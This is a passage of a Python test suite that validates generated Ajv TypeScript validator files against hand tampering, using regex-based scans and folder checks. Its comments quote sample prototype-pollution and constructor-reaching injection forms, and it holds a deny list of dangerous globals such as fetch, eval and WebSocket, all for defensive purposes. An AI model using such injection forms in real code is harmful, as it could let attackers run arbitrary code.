LOOP_HEAD_ANY = re.compile(LOOP_HEAD)
LOOP_VARIABLE_WRITE = re.compile(r"(?<![A-Za-z0-9_$.])(?:key|i)[0-9]+\s*(?:\+\+|--|" + ASSIGN_OP + r")|(?:\+\+|--)\s*(?:key|i)[0-9]+\b")
METHOD_SHORTHAND = re.compile(r"[{,]\s*(?!(?:if|for)\b)[A-Za-z_$][A-Za-z0-9_$]*\s*\(")


# The schema a `oneOf[N]` is read from: schemaN, then any chain of property-name segments (the 2.2 property grammar, as in subset.ts) and of branches of an outer
# oneOf (.oneOf[digits], a number in brackets only directly after .oneOf), then .oneOf. It is checked in two parts so that a long chain is checked in linear time:
# a name with no brackets in it is a ROOT (it starts at schemaN), and the name after a branch bracket is a TAIL (the rest of the chain), which counts only when the
# bracket before it was itself an accepted oneOf[N] access.
SEGMENTS = r"(?:\.[a-z][a-z0-9_]{0,47})*\.oneOf"
ONE_OF_ROOT = re.compile(r"schema[0-9]+" + SEGMENTS)
ONE_OF_TAIL = re.compile(SEGMENTS)
BRANCH = re.compile(r"\[[0-9]{1,28}\]\Z")


def bracket_problems(name, bare):
    """Computed keys: Ajv writes exactly two bracket accesses, data[iN] / dataN[iN] (an array element at a counter) and schemaN.<property names>.oneOf[N]; every
    other [ that follows a name, ], ) or `?.` is refused, so a key built at run time (data[k] with k = "constr" + "uctor") cannot be used. The text before a [ is
    found by stepping back over whitespace, however much there is, and then over the run of name characters and dots, so neither padding nor a long chain can
    move the root out of sight. Returns the problems and the index of the `]` of every accepted access: the only `]` that a `.` may follow."""
    out = []
    closes = set()
    branches = set()  # the index of the [ of every accepted oneOf[N] access that follows its name directly
    for match in re.finditer(r"\[", bare):
        end = match.start()
        while end > 0 and bare[end - 1].isspace():
            end -= 1
        if not re.search(r"[\w$\])}]$|\?\.$", bare[max(0, end - 2) : end]):
            continue  # an array literal, not an access (`?.[` is one, and so is `}[`: an object or function expression ends there)
        content = re.match(r"[^\]\n]*", bare[match.end() : match.end() + 200]).group()
        problem = access_problem(name, bare, match, end, content, branches)
        if problem is not None:
            out.append(problem)
        else:
            closes.add(match.end() + len(content))
    return out, closes


def access_problem(name, bare, match, end, content, branches):
    """The problem with the bracket access at MATCH, whose name ends at END, or None when it is one of the two Ajv writes. An accepted oneOf[N] is added to BRANCHES."""
    start = end
    while start > 0 and (bare[start - 1].isalnum() or bare[start - 1] in "_$."):
        start -= 1
    word = bare[start:end]
    branch = BRANCH.search(bare[max(0, start - 30) : start])
    chained = branch is not None and start - len(branch.group()) in branches
    one_of = (ONE_OF_TAIL if chained else ONE_OF_ROOT).fullmatch(word) is not None and re.fullmatch(r"[0-9]+", content) is not None
    direct = end == match.start()  # no space between the name and the bracket: Ajv writes none
    if one_of and direct:
        branches.add(match.start())
    element = branch is None and re.fullmatch(r"data[0-9]*", word) is not None and re.fullmatch(r"i[0-9]+", content) is not None
    if direct and (one_of or element):
        return None
    return f"{name}: a bracket access that is not one Ajv writes ({bare[max(0, end - 24) : end].strip()}[{content}])"


def is_member_dot(bare, dot, closes):
    prev = bare[dot - 1] if dot > 0 else ""
    nxt = bare[dot + 1] if dot + 1 < len(bare) else ""
    if prev.isdecimal() and nxt.isdecimal():
        return True  # a decimal number
    if not re.fullmatch(r"[A-Za-z_$]", nxt):
        return False
    if prev == "]":
        return dot - 1 in closes  # only the ] of an access that bracket_problems accepted: [data].length is no member access
    start = dot
    while start > 0 and (bare[start - 1].isalnum() or bare[start - 1] in "_$"):
        start -= 1
    return start < dot and re.fullmatch(r"[A-Za-z_$]", bare[start]) is not None  # a name, not a number: 0.5.x is no member access


def member_problems(name, bare, closes):
    """Member access, as an allow-list. Ajv writes a `.` only between a name and a name (validate12.errors, data.kind), after the `]` of a pinned bracket access
    (schema3.oneOf[0].properties), or inside a decimal number (0.5); never after whitespace, a `)` or a `}`, never before whitespace, never on a literal. So a receiver that is
    a parenthesised expression, an object literal, a function expression or a call ((data).pwn, {}["k"].x, f().x, data .pwn) is refused at its dot. The first bad dot is reported."""
    dot = bare.find(".")
    while dot != -1:
        if not is_member_dot(bare, dot, closes):
            return [f"{name}: a \".\" that is not a member access in a form Ajv writes ({bare[max(0, dot - 12) : dot + 12].strip()}): no receiver but a name or a pinned bracket access, and no space before or after"]
        dot = bare.find(".", dot + 1)
    return []


# Member chains, in one pass left to right. A chain is a root name, then .name and [...] segments one after the other with nothing between them. The roots are the names
# that no name or `]` and dot precede, so (data).x.y has the root x, and a chain is parsed once, from its root: a segment is jumped over, never scanned again from a
# later name, so the work is linear however long the chain is and however many brackets are nested in it.
ROOT = re.compile(r"(?<![\w$])(?<![\w$\]]\.)[A-Za-z_$][\w$]*", re.A)
NAME_RUN = re.compile(r"[\w$]+", re.A)  # the one definition of a name character: ASCII letters, digits, `_` and `$`
ASSIGN_AFTER = re.compile(r"\s*" + ASSIGNMENT, re.A)
STEP_AFTER = re.compile(r"\s*(?:\+\+|--)", re.A)


def stops_of(bare):
    """For each index, the index of the first `]` or newline at or after it (the text length when there is none), so that a bracket segment is jumped over."""
    stops = [len(bare)] * (len(bare) + 1)
    for i in range(len(bare) - 1, -1, -1):
        stops[i] = i if bare[i] in "]\n" else stops[i + 1]
    return stops


def chain_end(bare, index, stops):
    """The end of the chain whose root name ends at INDEX: the .name and [...] segments that follow it directly."""
    end = index
    while True:
        if bare.startswith(".", end):
            word = NAME_RUN.match(bare, end + 1)
            if word is None:
                return end
            end = word.end()
        elif bare.startswith("[", end) and bare.startswith("]", stops[end + 1]):
            end = stops[end + 1] + 1
        else:
            return end


def step_before(bare, start):
    end = start
    while end > 0 and bare[end - 1].isspace():
        end -= 1
    return bare[max(0, end - 2) : end] in ("++", "--")


def tampering_problems(name, bare):
    """An assignment to, or an increment of, a member of anything but the few roots Ajv writes: Object.hasOwn = isNaN, func9.call = f, data.x = 1."""
    out = []
    stops = stops_of(bare)
    for match in ROOT.finditer(bare):
        end = chain_end(bare, match.end(), stops)
        if end == match.end():
            continue  # a name with no member after it: bare assignments are decided by assignment_problems
        chain = bare[match.start() : end]
        assigned = ASSIGN_AFTER.match(bare, end)
        if assigned is not None and not ASSIGNABLE_TARGET.fullmatch(chain):
            out.append(f"{name}: an assignment to a member of {match.group()} ({chain}{assigned.group().rstrip()}): Ajv assigns only to validate.errors, evaluated.props and the like")
        if STEP_AFTER.match(bare, end) is not None or step_before(bare, match.start()):
            out.append(f"{name}: an increment or decrement of a member ({chain}): Ajv writes none")
    return out


# Three small patterns, not one: a name assigned or compounded, a name stepped after it (x++), and a name stepped before it (++x).
ASSIGNED_NAME = re.compile(r"(?<![\w$.])([A-Za-z_$][\w$]*)\s*" + ASSIGNMENT, re.A)
STEPPED_AFTER = re.compile(r"(?<![\w$.])([A-Za-z_$][\w$]*)\s*(?:\+\+|--)", re.A)
STEPPED_BEFORE = re.compile(r"(?:\+\+|--)\s*([A-Za-z_$][\w$]*)", re.A)
DECLARED_NAME = re.compile(r"(?<![\w$])(const|let|var)\s+([A-Za-z_$][\w$]*)", re.A)


def assignment_problems(name, code):
    """A bare name is assigned, compounded or stepped only if the module declares it with let or var: `isNaN = f`, `isFinite ||= f`, `undefined = 1`, `Object++`,
    `func63 = f` (the import), `schema28 = null` (a const name) and a parameter such as `data = f` all write to something Ajv's code never writes to."""
    bare = SIGNATURE.sub("", code)  # the defaults of the one signature (rootData=data) are not assignments
    assignable = set()  # the names declared with let or var: a const name is never a target
    heads = set()  # where each declared name stands in its own declaration: `const x = 1` declares x, it does not assign it
    for m in DECLARED_NAME.finditer(bare):
        if m.group(1) != "const":
            assignable.add(m.group(2))
        heads.add(m.start(2))
    for start, _, kind in declarators(bare)[0]:
        found = name_of(bare, start)
        if found is None:
            continue
        if kind != "const":
            assignable.add(found[1])
        heads.add(start + found[0])
    unknown = {m.group(1) for pattern in (ASSIGNED_NAME, STEPPED_AFTER, STEPPED_BEFORE) for m in pattern.finditer(bare) if m.group(1) not in assignable and m.start(1) not in heads}
    return [f"{name}: an assignment to, or an increment of, {target}, which the module does not declare with let or var (Ajv assigns only to its own let locals: a const name, a global such as isNaN, a parameter or the import is never a target)" for target in sorted(unknown)]


GLOBAL_CALL = re.compile(r"(?<![\w$.])(?:isNaN|isFinite)(?![\w$])(?!\(data[0-9]*\))")


def global_call_problems(name, bare):
    """isNaN and isFinite are the allowed globals that can be called; Ajv calls them on the input only, isNaN(data1). Any other use (an alias, a read, isNaN["k"]) is refused."""
    if GLOBAL_CALL.search(bare):
        return [f"{name}: isNaN or isFinite used other than as isNaN(dataN) or isFinite(dataN) (an alias, a read or a member: Ajv calls them on the input only)"]
    return []


def shape_problems(name, bare):
    """What Ajv never writes: an arrow function, a method shorthand (both bind parameters), an optional call `?.(`, `new` before anything but `RegExp`, and a write to a loop variable outside its for head."""
    out = []
    if "=>" in bare:
        out.append(f"{name}: an arrow function (=>) (Ajv emits none)")
    if re.search(r"\?\.\s*\(", bare):
        out.append(f"{name}: an optional call (?.( ) (Ajv emits none: it would call something that may be absent)")
    if re.search(r"(?<![\w$.])new(?![\w$])(?! RegExp\()", bare):
        out.append(f"{name}: new before anything other than RegExp (Ajv emits none: it would construct a function the module declares)")
    if METHOD_SHORTHAND.search(bare):
        out.append(f"{name}: a method shorthand or a call right after {{ or , (it can bind parameters; Ajv emits none)")
    if LOOP_VARIABLE_WRITE.search(LOOP_HEAD_ANY.sub("for(){", bare)):
        out.append(f"{name}: a loop variable (keyN, iN) written outside its for head: it must stay the loop key or counter")
    problems, closes = bracket_problems(name, bare)
    if re.search(r"[)\]}]\s*\(|\A\s*\(|[;{]\s*\(", bare):
        out.append(f"{name}: a ( that starts a statement or follows ), ] or }} (a call of an expression's result, or a parenthesised statement: Ajv emits none)")
    structure = structure_scan(bare)[0]
    return out + ([] if structure is None else [f"{name}: {structure}"]) + member_problems(name, bare, closes) + problems


# The tables at the end of a validators module, whole: nothing but rows of `"wire name": validate_<file>_<def>,` between the braces.
TABLE = re.compile(r"export const (?:request|response|event)Validators = Object\.freeze\(Object\.assign\(Object\.create\(null\), \{\n(?:  +0 : validate_[A-Za-z0-9_]+,\n)*\}\)\);")


def table_problems(name, bare):
    """A table is the whole statement Ajv's generator writes, not only its first call: every Object.freeze( belongs to one."""
    spans = [m.span() for m in TABLE.finditer(bare)]
    return [f"{name}: an Object.freeze that is not a whole dispatch table statement" for m in re.finditer(r"Object\.freeze\(", bare) if not any(a <= m.start() < b for a, b in spans)]


def occurs(text, word, pattern):
    """True when PATTERN matches TEXT at some place where WORD occurs."""
    i = text.find(word)
    while i != -1:
        if pattern.match(text, i):
            return True
        i = text.find(word, i + 1)
    return False


def regular_bytes(path):
    """The bytes of PATH, which must be a regular file (lstat: a link, directory or special file is not)."""
    if not stat.S_ISREG(os.lstat(path).st_mode):
        raise OSError("not a regular file")
    return path.read_bytes()


def manifest_names(generated):
    """The file names and the declared type names the manifest lists, or a list of problems."""
    try:
        doc = json.loads(regular_bytes(generated / MANIFEST))
    except (OSError, ValueError) as error:
        return None, None, [f"{MANIFEST}: {error}"]
    shape = isinstance(doc, dict) and set(doc) == {"generator", "files", "type_names"}
    files = doc["files"] if shape else None
    names = doc["type_names"] if shape else None
    if not isinstance(files, list) or files != sorted(set(files)) or not all(isinstance(n, str) and GENERATED_NAME.match(n) for n in files):
        return None, None, [f"{MANIFEST}: not {{generator, files, type_names}} with a sorted list of generated .ts names"]
    if not isinstance(names, list) or names != sorted(set(names)) or not all(isinstance(n, str) and TYPE_NAME.fullmatch(n) for n in names):
        return None, None, [f"{MANIFEST}: type_names is not a sorted list of type names"]
    return files, set(names), []


def folder_problems(generated, files):
    """The folder against the closed set: the listed files and the manifest, each a regular file, nothing else, nothing missing."""
    allowed = {*files, MANIFEST}
    out = []
    found = set()
    for entry in sorted(os.scandir(generated), key=lambda e: e.name):
        found.add(entry.name)
        if entry.name not in allowed:
            out.append(f"{entry.name}: not written by the generators (generated/ holds only generator output)")
        elif not stat.S_ISREG(entry.stat(follow_symlinks=False).st_mode):
            out.append(f"{entry.name}: not a regular file")
    out.extend(f"{name}: missing" for name in sorted(allowed - found))
    return out


def position_problems(name, kind, bare, state, number, declared_name=None):
    """The rules of position the line grammar cannot see: a head only at the top, a property only inside an open object, a union row only after a line
    that awaits one, each name once. STATE is [depth, {depth: awaiting rows}, declared names]."""
    at = f"{name} line {number}"
    out = []
    depth, awaiting, declared = state
    if kind == "head" and depth > 0:
        out.append(f"{at}: a declaration inside an open type")
    if kind == "head" and declared_name in declared:
        out.append(f"{at}: {declared_name} is declared twice")
    if kind == "property" and depth == 0:
        out.append(f"{at}: a property outside an open interface or object type")
    if kind == "union" and not awaiting.get(depth):
        out.append(f"{at}: a union row with no union open")
    if kind == "closer" and depth == 0:
        out.append(f"{at}: a closing brace with nothing open")
    if declared_name is not None:
        declared.add(declared_name)
    opens, closes = bare.count("{"), bare.count("}")
    state[0] = max(0, depth + opens - closes)
    if opens > closes:
        awaiting[state[0]] = False
    if opens == 0 and closes == 0 and bare.endswith(("=", ":", "<")):  # `=`, `:` and `Array<` each wait for a type, and a union may follow
        awaiting[depth] = True
    elif bare.endswith(";") and opens <= closes:
        awaiting[state[0]] = False
    return out


def types_problems(name, text, type_names):
    """types.ts only declares types: every line fits the grammar above and sits where it may (position_problems), every comment is a plain `// ` comment
    (no `///` directive, no @ts- pragma), it declares exactly the names the schema gives once each, and every word is a keyword, one of those names or a
    property name."""
    out = []
    state = [0, {}, set()]
    declared = set()
    for number, line in enumerate(text.split("\n"), 1):
        if line == "":
            continue
        if line.startswith("//"):
            if not line.startswith("// ") or "@ts-" in line:
                out.append(f"{name} line {number}: a comment that is not a plain `// ` comment (a triple-slash directive or a @ts- pragma)")
            continue
        bare = STRING_LITERAL.sub('""', line)
        head = HEAD_TYPE.fullmatch(bare) or HEAD_INTERFACE.fullmatch(bare)
        if head:
            declared.add(head.group(1))
            if head.group(1) not in type_names:
                out.append(f"{name} line {number}: declares {head.group(1)}, which the schema does not give")
            out += position_problems(name, "head", bare, state, number, head.group(1))
        elif PROPERTY.fullmatch(bare):
            out += position_problems(name, "property", bare, state, number)
        elif UNION_ROW.fullmatch(bare):
            out += position_problems(name, "union", bare, state, number)
        elif CLOSER.fullmatch(bare):
            out += position_problems(name, "closer", bare, state, number)
        else:
            out.append(f"{name} line {number}: not a declaration, a property, a union row or a closing brace")
        for word in WORD.finditer(bare):
            if word.group() not in WORDS | type_names and not re.match(r"\??:", bare[word.end():]):
                out.append(f"{name} line {number}: the word {word.group()} is not part of a type declaration")
    if state[0] > 0:
        out.append(f"{name}: a type is still open at the end")
    out.extend(f"{name}: the schema gives {n}, which is not declared" for n in sorted(type_names - declared))
    return out


def file_problems(name, text, schema_digest, type_names, identifiers, derived):
    out = []
    if len(text.encode("utf-8")) > BUDGET:
        out.append(f"{name}: over the {BUDGET} byte budget")
    if "\r" in text or "\u2028" in text or "\u2029" in text:
        out.append(f"{name}: a CR, U+2028 or U+2029")
    header = HEADER.match(text)
    if header is None or header.group(1) != schema_digest:
        out.append(f"{name}: the header DIGEST is not contract/schema/DIGEST")
    scanned = text if name == "types.ts" else "\n".join(line for line in text.split("\n") if not IMPORT_LINE.match(line))
    for label, word, pattern in DENIED:
        if occurs(scanned, word, pattern) and f"{name}: {label}" not in out:
            out.append(f"{name}: {label}")
    imports = ANY_IMPORT.findall(text)
    if name == "types.ts":
        if imports:
            out.append(f"{name}: an import")
        out.extend(types_problems(name, text, type_names))
        return out
    import_lines = [line for line in text.split("\n") if ANY_IMPORT.match(line)]
    lines = text.split("\n")
    if len(lines) < 4 or not all(line.startswith("// ") for line in lines[:3]) or lines[2] != "// @ts-nocheck":
        out.append(f"{name}: the first three lines must be comments, the third \"// @ts-nocheck\"")
    # Comments may stand wherever \s* does, so strip the string literals from the body (after the three header lines, without the one allowed
    # import) and refuse what Ajv never emits: a /, a ' or a backtick, and the word import.
    body = "\n".join(line for line in lines[3:] if not IMPORT_LINE.match(line))
    # Each literal becomes the quote-free placeholder " 0 " (spaced, so no keyword fuses with it: import"x" would be import0), so a " or a \ still left belongs to a literal the pattern cannot consume: an
    # unterminated one, or one with a backslash-newline continuation (which JavaScript joins and this pattern does not).
    bare = STRING_LITERAL.sub(" 0 ", body)
    # A module imports the vendored length function exactly when it calls it: one import, of this one form, whose name is the name the module calls (funcN( on
    # the input), and none when nothing is called. A module whose import is deleted would call a name that is not there, or a hand edit could point the call elsewhere.
    called = set(re.findall(r"(?<![\w$.])(func[0-9]+)\(", bare))
    imported = {m.group(1) for line in import_lines if (m := IMPORT_LINE.match(line))}
    if len(imports) != len(import_lines) or len(import_lines) != len(imported) or called != imported or len(called) > 1:
        out.append(f"{name}: want exactly one import funcN from \"../ucs2length\", of that form, when the module calls funcN( for a length, with the name it calls, and none when it does not")
    if re.search(r"[^\t\n\x20-\x7e]", bare):
        out.append(f"{name}: a character outside printable ASCII (or a tab or newline) outside a double-quoted string (Ajv emits none: a non-ASCII name is read differently by different tools)")
    if re.search(r"[/'`\"\\]", bare):
        out.append(f"{name}: a /, ' or backtick, or a quote or backslash, outside a double-quoted one-line string (a comment, regex literal, division, template, line continuation or unterminated string; Ajv emits none)")
    # import"spec"; is a side-effect import with no space, so the text import is refused anywhere, fused into a word or not; and the only export
    # Ajv writes is `export const`.
    if "import" in bare:
        out.append(f"{name}: the text import outside the one allowed import line, even fused into a word")
    if re.search(r"export(?! const )", bare):
        out.append(f"{name}: an export that is not `export const`")
    # Reaching a constructor, a prototype or the accessor hooks needs no string trick (Object.constructor?.("...")(), Object.getPrototypeOf(f).constructor,
    # Object.prototype.polluted = true), so the text is refused outside string literals; a hand edit that assigns to a built-in member is refused too.
    # Targets and built-in calls are checked on the text as it stands, before the one allowed read is taken out, so that read cannot hide a target.
    out += target_problems(name, bare)
    out += builtin_problems(name, bare, json.loads(identifiers)["members"])
    out += alias_problems(name, bare)
    out += shape_problems(name, bare)
    out += table_problems(name, bare)
    unread = ALLOWED_READ.sub("", bare)
    for word in BANNED_WORDS:
        # a whole token: data.prototype_id is a property of another name and passes, .prototype and .constructor are refused
        if re.search(r"(?<![A-Za-z0-9_$])" + re.escape(word) + r"(?![A-Za-z0-9_$])", unread):
            out.append(f"{name}: the text {word} outside a string literal (a way to the function constructor or a prototype; Ajv emits none)")
    out += tampering_problems(name, bare)
    out += assignment_problems(name, bare)
    out += global_call_problems(name, bare)
    out += identifier_problems(name, bare, identifiers, derived)
    pins = SCHEMA_DIGEST.findall(text)
    if pins != [schema_digest]:
        out.append(f"{name}: SCHEMA_DIGEST is not contract/schema/DIGEST")
    return out


FIXED_TYPE_NAMES = {"RequestFrames", "ResponseFrames", "EventFrames", "ErrorFrame"}


def pascal(key):
    """`authored_label_r_n` is AuthoredLabelRN: the generator's pascal(), over the ASCII keys the schema allows."""
    return "".join(part[:1].upper() + part[1:] for part in key.split("_"))


def expected_type_names(contract):
    """The names types.ts must declare, from the committed schema outside generated/: one per $defs key of each schema file that index.json
    lists with an $id, PascalCased, with the file stem in front where two files define the same key, and the four the generator declares."""
    try:
        index = json.loads(regular_bytes(contract / "schema" / "index.json"))
        defs = {}
        for row in index["files"]:
            if row["id"] is not None:
                defs[row["path"]] = list(json.loads(regular_bytes(contract / "schema" / row["path"]))["$defs"])
    except (OSError, ValueError, KeyError, TypeError) as error:
        return None, [f"schema: cannot derive the type names: {error!r}"]
    counts = {}
    for keys in defs.values():
        for key in keys:
            counts[pascal(key)] = counts.get(pascal(key), 0) + 1
    names = set(FIXED_TYPE_NAMES)
    for path, keys in defs.items():
        stem = pascal(path.removesuffix(".schema.json"))
        names.update(pascal(key) if counts[pascal(key)] == 1 else stem + pascal(key) for key in keys)
    return names, []


@functools.lru_cache(maxsize=64)
def cached_file_problems(name, text, schema_digest, type_names, identifiers, derived):
    """file_problems, remembered: the tamper tests check the same megabytes of unchanged files many times."""
    return tuple(file_problems(name, text, schema_digest, type_names, identifiers, derived))


def generated_problems(contract):
    """Every problem of CONTRACT/generated, empty when it is what the generators write. CONTRACT is apps/dashboard/src/lib/contract."""
    generated = contract / "generated"
    try:
        schema_digest = regular_bytes(contract / "schema" / "DIGEST").decode("ascii")
    except (OSError, ValueError) as error:
        return [f"schema/DIGEST: {error}"]
    if not DIGEST_LINE.match(schema_digest):
        return ["schema/DIGEST: not one lower-case SHA-256 line"]
    files, type_names, out = manifest_names(generated)
    if files is None:
        return out
    out += folder_problems(generated, files)
    # The manifest is written by the generator, so it only attests; the names are derived here from the schema, which no generated file feeds.
    expected, problems = expected_type_names(contract)
    if expected is None:
        return out + problems
    if type_names != expected:
        out.append(
            f"manifest.json: type_names differ from the names the schema gives: extra {sorted(type_names - expected)}, missing {sorted(expected - type_names)}")
    type_names = expected
    try:
        identifiers = regular_bytes(contract / IDENTIFIER_LIST).decode("utf-8")
        json.loads(identifiers)
        derived = frozenset(export_names(contract))
    except (OSError, ValueError, KeyError, TypeError) as error:
        return out + [f"{IDENTIFIER_LIST}: cannot read the list or derive the export names: {error!r}"]
    for name in files:
        try:
            text = regular_bytes(generated / name).decode("utf-8")
        except (OSError, ValueError) as error:
            out.append(f"{name}: {error}")
            continue
        out += cached_file_problems(name, text, schema_digest.strip(), frozenset(type_names), identifiers, derived)
    try:
        regular_bytes(contract / "ucs2length.ts")
    except OSError:
        out.append("ucs2length.ts: missing from contract/ (it is hand-written and sits beside generated/, not in it)")
    return out


# The names the review of the allowlist said must never be on it; the pinned lists hold none of them (a test says so).
REVIEW_DANGEROUS = (
    "globalThis", "window", "self", "document", "fetch", "XMLHttpRequest", "WebSocket", "Worker", "Function", "eval", "Reflect", "Proxy", "Promise",
    "import", "location", "navigator", "setTimeout", "setInterval", "queueMicrotask",
)


class CommittedGeneratedTest(unittest.TestCase):
    def test_the_committed_generated_folder_is_the_closed_set_and_clean(self):
        self.assertEqual(generated_problems(CONTRACT), [])

    def test_the_broad_fixture_passes_the_same_check(self):
        """harness/broad-fixture/ holds a scratch schema that uses every shape of the portable subset and what both generators render from it (broad.spec.ts
        renders it again on every run and fails if the copy is stale; `run.sh write-broad-fixture` writes it). The Python rules cannot run the generators, so they
        are held to this output here. The generated .ts files are stored with `.txt` added, so no scanner reads them as source; they are given their names back in
        a scratch copy, and nothing in the fixture is ever imported or compiled."""
        import copy_back

        self.assertEqual(
            sorted(str(path.relative_to(FIXTURE)) for path in FIXTURE.rglob("*") if path.is_file() or path.is_symlink()),
            sorted(copy_back.GENERATED_FILES["broad"]),
            "the fixture holds exactly the names the copy-back writes",
        )
        self.assertEqual([path for path in FIXTURE.rglob("*") if path.suffix == ".ts" or path.is_symlink() or not (path.is_file() or path.is_dir())], [])
        with tempfile.TemporaryDirectory() as scratch:
            contract = Path(scratch) / "contract"
            contract.mkdir()
            shutil.copytree(FIXTURE / "schema", contract / "schema")
            (contract / "generated").mkdir()
            for path in (FIXTURE / "generated").iterdir():
                shutil.copy2(path, contract / "generated" / path.name.removesuffix(".txt"))
            shutil.copy2(CONTRACT / IDENTIFIER_LIST, contract / IDENTIFIER_LIST)
            shutil.copy2(CONTRACT / "ucs2length.ts", contract / "ucs2length.ts")
            self.assertEqual(generated_problems(contract), [])
            code = "\n".join((contract / "generated" / n).read_text() for n in ("validators-requests.ts", "validators-responses.ts", "validators-events.ts"))
            types = (contract / "generated" / "types.ts").read_text()
        # it really uses the shapes: an inline item read from an array, nested counted loops, evaluated properties, a oneOf branch below the root checked against
        # its own property list, and long unions inside Array<...>
        self.assertRegex(code, r"let data[0-9]+ = data[0-9]*\[i[0-9]+\];")
        self.assertRegex(code, r"for\(let i[0-9]+=0; i[0-9]+<len[0-9]+; i[0-9]+\+\+\)\{")
        self.assertRegex(code, r"passing[0-9]+ = \[passing[0-9]+, [0-9]+\]")
        self.assertRegex(code, r"evaluated[0-9]+\.props = props[0-9]+;")
        self.assertRegex(code, r"schema[0-9]+\.properties\.nested_wide_one_of\.items\.items\.oneOf\[[0-9]+\]\.properties")
        # a oneOf nested in a oneOf branch below a property (two levels), and three levels nested at the root of a def: the branches are read at oneOf[N] in the chain
        self.assertRegex(code, r"schema[0-9]+\.properties\.nested_obj\.properties\.pick\.oneOf\[1\]\.properties\.sub\.oneOf\[[0-9]+\]\.properties")
        self.assertRegex(code, r"schema[0-9]+\.oneOf\[1\]\.properties\.sub\.oneOf\[1\]\.properties\.deep\.oneOf\[[0-9]+\]\.properties")
        self.assertRegex(types, r'Array<\n\s+\| "member_00"')
        self.assertRegex(types, r"long_union_items\??:\s*Array<\n\s+\| LeafKindNumber1")
        self.assertRegex(types, r"Array<Array<Array<number>>>")

    def test_no_source_file_holds_a_raw_line_separator(self):
        """A raw U+2028 or U+2029 is a line break to JavaScript and some editors, and invisible in a diff: sources spell them as escapes."""
        roots = (Path(__file__).parent, CONTRACT, CONTRACT / "generated")
        found = []
        for root in roots:
            for path in sorted(p for p in root.iterdir() if p.is_file() and p.suffix in (".py", ".sh", ".md", ".ts", ".json")):
                text = path.read_text(encoding="utf-8")
                if "\u2028" in text or "\u2029" in text or "\x85" in text:
                    found.append(path.name)
        self.assertEqual(found, [])

    def test_the_manifest_names_the_split_validators_and_the_types(self):
        files, type_names, problems = manifest_names(CONTRACT / "generated")
        self.assertEqual(problems, [])
        self.assertEqual(files, ["types.ts", "validators-events.ts", "validators-requests.ts", "validators-responses.ts"])


def small_module(text):
    """A few KB of a real validators module: the header lines, the first two functions and the dispatch tables. The tamper tests append a line to it and
    check the whole folder again, so a small module keeps each check short; the committed files are checked whole by CommittedGeneratedTest."""
    starts = [m.start() for m in re.finditer(r"\nfunction validate", text)]
    tables = re.search(r"\nexport const (?:request|response|event)Validators", text).start()
    small = text[: starts[2] + 1] + text[tables + 1 :]
    # the module keeps its import only if the part kept still calls the imported length function (a module imports it exactly when it calls it)
    if not re.search(r"(?<![\w$.])func[0-9]+\(", "\n".join(line for line in small.split("\n") if not IMPORT_LINE.match(line))):
        small = "\n".join(line for line in small.split("\n") if not IMPORT_LINE.match(line))
    return small


class TamperedGeneratedTest(unittest.TestCase):
    """Each case edits a scratch copy of the committed folder the way a hand edit would, and the check must say so."""

    def setUp(self):
        self.scratch = tempfile.TemporaryDirectory()
        self.contract = Path(self.scratch.name) / "contract"
        self.contract.mkdir()
        shutil.copytree(CONTRACT / "generated", self.contract / "generated")
        shutil.copytree(CONTRACT / "schema", self.contract / "schema")
        shutil.copy2(CONTRACT / IDENTIFIER_LIST, self.contract / IDENTIFIER_LIST)
        shutil.copy2(CONTRACT / "ucs2length.ts", self.contract / "ucs2length.ts")
        self.generated = self.contract / "generated"
        # the tamper cases check the folder again after each edit: the three validators modules are small modules here (see small_module)
        for name in ("validators-requests.ts", "validators-responses.ts", "validators-events.ts"):
            module = self.generated / name
            module.write_text(small_module(module.read_text()))
        self.pristine = {path.name: path.read_text() for path in self.generated.iterdir() if path.is_file()}
        self.assertEqual(generated_problems(self.contract), [])

    def tearDown(self):
        self.scratch.cleanup()

    def restore(self, name):
        """Put a file back as setUp left it."""
        (self.generated / name).write_text(self.pristine[name])

    def edit(self, name, change):
        path = self.generated / name
        path.write_text(change(path.read_text(encoding="utf-8")), encoding="utf-8", newline="")

    def assert_problem(self, text):
        problems = generated_problems(self.contract)
        self.assertTrue(any(text in problem for problem in problems), f"wanted {text!r} in {problems}")

    def test_an_extra_file_is_refused(self):
        for name in ("hand.ts", "ucs2length.ts", ".gitkeep", "validators.ts", "types.ts.copy-back.tmp"):
            with self.subTest(name=name):
                (self.generated / name).write_text("export const x = 1;\n")
                self.assert_problem(f"{name}: not written by the generators")
                (self.generated / name).unlink()
        self.assertEqual(generated_problems(self.contract), [])

    def test_a_directory_a_symlink_and_a_special_file_are_refused_by_lstat(self):
        outside = Path(self.scratch.name) / "outside.ts"
        outside.write_text("export {};\n")
        (self.generated / "dir").mkdir()
        self.assert_problem("dir: not written by the generators")
        (self.generated / "dir").rmdir()
        (self.generated / "link.ts").symlink_to(outside)
        self.assert_problem("link.ts: not written by the generators")
        (self.generated / "link.ts").unlink()
        # a listed name replaced by a link, even to a file with the same bytes, is not a regular file
        target = self.generated / "types.ts"
        data = target.read_bytes()
        target.unlink()
        outside.write_bytes(data)
        target.symlink_to(outside)
        self.assert_problem("types.ts: not a regular file")
        target.unlink()
        os.mkfifo(target)
        self.assert_problem("types.ts: not a regular file")
        target.unlink()
        target.mkdir()
        self.assert_problem("types.ts: not a regular file")

    def test_a_missing_file_is_refused(self):
        for name in ("types.ts", "validators-events.ts", "validators-requests.ts", "validators-responses.ts", MANIFEST):
            with self.subTest(name=name):
                saved = (self.generated / name).read_bytes()
                (self.generated / name).unlink()
                self.assert_problem(f"{name}" if name != MANIFEST else "manifest.json:")
                (self.generated / name).write_bytes(saved)
        self.assertEqual(generated_problems(self.contract), [])

    def test_a_manifest_that_does_not_match_the_folder_is_refused(self):
        saved = (self.generated / MANIFEST).read_text()
        self.edit(MANIFEST, lambda t: t.replace('"types.ts"', '"extra.ts",\n    "types.ts"'))
        self.assert_problem("extra.ts: missing")
        (self.generated / MANIFEST).write_text(saved)
        self.edit(MANIFEST, lambda t: t.replace('"types.ts"', '"types.ts",\n    "extra.ts"'))
        self.assert_problem("manifest.json: not {generator, files, type_names}")  # not sorted
        for bad in ('{"files": []}', "[]", "{", '{"generator": "x", "files": ["../x.ts"]}', '{"generator": "x", "files": ["a.json"]}',
                    '{"generator": "x", "files": ["manifest.json"]}'):
            with self.subTest(bad=bad):
                (self.generated / MANIFEST).write_text(bad)
                self.assert_problem("manifest.json")

    def test_a_digest_that_is_not_the_schema_digest_is_refused(self):
        other = "0" * 64
        self.edit("types.ts", lambda t: re.sub(r"\(DIGEST [0-9a-f]{64}\)", f"(DIGEST {other})", t, count=1))
